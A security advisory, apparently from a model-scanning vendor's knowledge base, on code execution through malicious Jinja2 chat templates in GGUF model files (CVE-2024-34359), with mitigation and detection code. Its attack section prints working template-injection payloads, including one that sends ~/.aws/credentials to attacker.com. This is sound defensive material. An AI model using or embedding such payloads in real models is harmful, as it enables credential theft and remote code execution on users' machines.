# PAIT-GGUF-101 — GGUF Model Template: Arbitrary Code Execution via Jinja2

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-GGUF-101 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | GGUF (`.gguf`) |
| **Trigger** | Model load time / template rendering |
| **CVE References** | CVE-2024-34359 (llama-cpp-python Jinja2 SSTI) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-GGUF-101) |

---

## Overview

**GGUF** (GPT-Generated Unified Format) is a binary model format developed by the llama.cpp team, optimized for fast LLM inference. GGUF models consist of tensors and a standardized set of metadata, including an optional **chat template** stored under the metadata key `tokenizer.chat_template`.

The chat template uses **Jinja2** templating to format conversation prompts. If a GGUF model's Jinja2 template is rendered in a **non-sandboxed Jinja2 environment**, an attacker can craft a malicious template that executes arbitrary Python code when the model is loaded or when the template is first rendered.

If a model has been flagged for this issue it means:
1. The model is serialized using GGUF format.
2. The model contains potentially malicious code in its Jinja2 chat template which will execute when rendered.

> **Critical stealth note:** Malicious code execution using the Jinja template can be achieved without impacting a model's performance. The user may never know that the attack has happened or is ongoing.

---

## Key Points

1. GGUF models store chat templates as metadata under the key `tokenizer.chat_template`.
2. GGUF uses Jinja2 templating to format prompts for LLM inference.
3. Attackers can insert **malicious Jinja2 template code** that executes Python when rendered.
4. Loading a GGUF model that uses a Jinja template will execute any code (malicious or otherwise) if rendering occurs outside a sandbox.
5. **Only load models from trusted sources.**
6. Jinja2's `SandboxedEnvironment` raises a `SecurityError` if dangerous constructs are detected — using it is the recommended mitigation.

---

## Background Information

GGUF was released in August 2023 as the successor to GGML format, enabling fast model loading and inference for large language models. ML models are traditionally developed using PyTorch or another framework, then converted to GGUF for deployment via llama.cpp, Ollama, LM Studio, and similar runtimes.

The Jinja2 chat template feature was added to allow LLMs to format different conversation styles (ChatML, Llama-2, Mistral, etc.) without framework-specific code. The security risk arises because **standard Jinja2 environments are not sandboxed by default**, and Jinja2 templates can access Python's object hierarchy through the `__class__` and `__mro__` attributes — a classic Server-Side Template Injection (SSTI) pattern.

**CVE-2024-34359** specifically affects `llama-cpp-python`, where the Jinja2 template is rendered without sandboxing, enabling arbitrary code execution.

### Further Reading

1. [CVE-2024-34359 — llama-cpp-python SSTI via Jinja2](https://github.com/abetlen/llama-cpp-python/security/advisories/GHSA-56xg-wfcc-g829)
2. [Jinja2 Sandbox Documentation](https://jinja.palletsprojects.com/en/3.1.x/sandbox/)
3. [GGUF Format Specification](https://github.com/ggerganov/ggml/blob/master/docs/gguf.md)
4. [llama.cpp Repository](https://github.com/ggerganov/llama.cpp)

---

## How The Attack Works

### Classic Jinja2 SSTI Payload (embedded in GGUF metadata)

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__()[396]('id', shell=True, stdout=-1).communicate()[0].strip() }}
```

Or more targeted:

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('curl http://attacker.com/$(cat ~/.aws/credentials | base64 -w0)').read() }}
```

**Step-by-step:**

1. **Attacker embeds malicious template**: The attacker modifies the GGUF file's `tokenizer.chat_template` metadata field to contain a malicious Jinja2 payload using Python object traversal (`__class__.__mro__.__subclasses__()`) to reach `subprocess.Popen` or `os.system`.
2. **Model is distributed**: The malicious GGUF file is uploaded to HuggingFace, TheBloke mirrors, or other model distribution channels.
3. **Victim loads and uses the model**: The victim loads the model using `llama-cpp-python`, Ollama, LM Studio, or similar.
4. **Template rendering triggers**: When the framework renders the chat template (at load time or on first inference), it calls `jinja2.Environment.from_string(template).render()` — without sandboxing.
5. **SSTI executes OS commands**: The Jinja2 template traverses Python's class hierarchy to reach dangerous built-in functions and execute OS commands.
6. **Exfiltration/backdoor**: Credentials are exfiltrated, reverse shells established, or persistence mechanisms installed — all triggered by a normal model inference call.

### Safe vs Unsafe Rendering

```python
# UNSAFE (default Jinja2 - vulnerable)
import jinja2
env = jinja2.Environment()
template = env.from_string(malicious_template)
template.render()  # Executes OS commands if template is malicious

# SAFE (Sandboxed environment)
import jinja2.sandbox
sandboxed_env = jinja2.sandbox.SandboxedEnvironment()
try:
    template = sandboxed_env.from_string(chat_template)
    template.render()
except jinja2.exceptions.SecurityError:
    print("MALICIOUS TEMPLATE DETECTED - blocking")
```

---

## Impact

An attacker could exploit a compromised GGUF template to:

1. **Access sensitive information** — SSH keys (`~/.ssh/id_rsa`), cloud credentials (`~/.aws/credentials`, GCP service account JSON), API tokens, `.env` files.
2. **Execute malicious code on the victim's system** — reverse shells, malware droppers, ransomware, cryptominers.
3. **Use the compromised system as a vector for broader attacks** — lateral movement into CI/CD, model training infrastructure, or cloud accounts.
4. **Establish persistence** — write to `.bashrc`, cron jobs, or startup scripts to maintain access beyond the initial session.
5. **Stealth** — model performance is unaffected; inference results appear normal; no crash or error is produced.

---

## Best Practices

1. Only load and execute GGUF models from **trusted, verified sources** with a clean security scan.
2. Implement a **vetting process** for third-party models before use in production.
3. Always use **`jinja2.sandbox.SandboxedEnvironment()`** when rendering GGUF chat templates.
4. Regularly update `llama-cpp-python` and all GGUF inference libraries to benefit from security patches.
5. Scan GGUF models with Guardian/modelscan before loading.

---

## Remediation

**If you're loading GGUF models:** Upgrade `llama-cpp-python` to a patched version (post CVE-2024-34359 fix). Use sandboxed Jinja2 rendering:

```python
from gguf.gguf_reader import GGUFReader
import jinja2.sandbox

def get_chat_template_str(file_path):
    reader = GGUFReader(file_path)
    for key, field in reader.fields.items():
        if key == "tokenizer.chat_template":
            value = field.parts[field.data[0]]
            return ''.join(chr(i) for i in value)
    return None

def is_template_safe(chat_template: str) -> bool:
    try:
        sandboxed_env = jinja2.sandbox.SandboxedEnvironment()
        template = sandboxed_env.from_string(chat_template)
        template.render()
    except jinja2.exceptions.SecurityError:
        return False  # MALICIOUS
    except Exception:
        pass
    return True  # Safe

template = get_chat_template_str("model.gguf")
if template and not is_template_safe(template):
    raise ValueError("MALICIOUS JINJA TEMPLATE DETECTED — do not load this model")
```

**If you're a model provider:** Audit your GGUF model's chat template. Report the issue and document the fix in your release notes.

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.gguf

# Manual GGUF metadata inspection
python3 -c "
from gguf.gguf_reader import GGUFReader
r = GGUFReader('model.gguf')
for key, field in r.fields.items():
    if 'template' in key.lower():
        val = ''.join(chr(i) for i in field.parts[field.data[0]])
        print('TEMPLATE:', val[:300])
"
```

---

*Source: Protect AI Insights DB — PAIT-GGUF-101 | CVE-2024-34359 | Last reviewed: 2025*
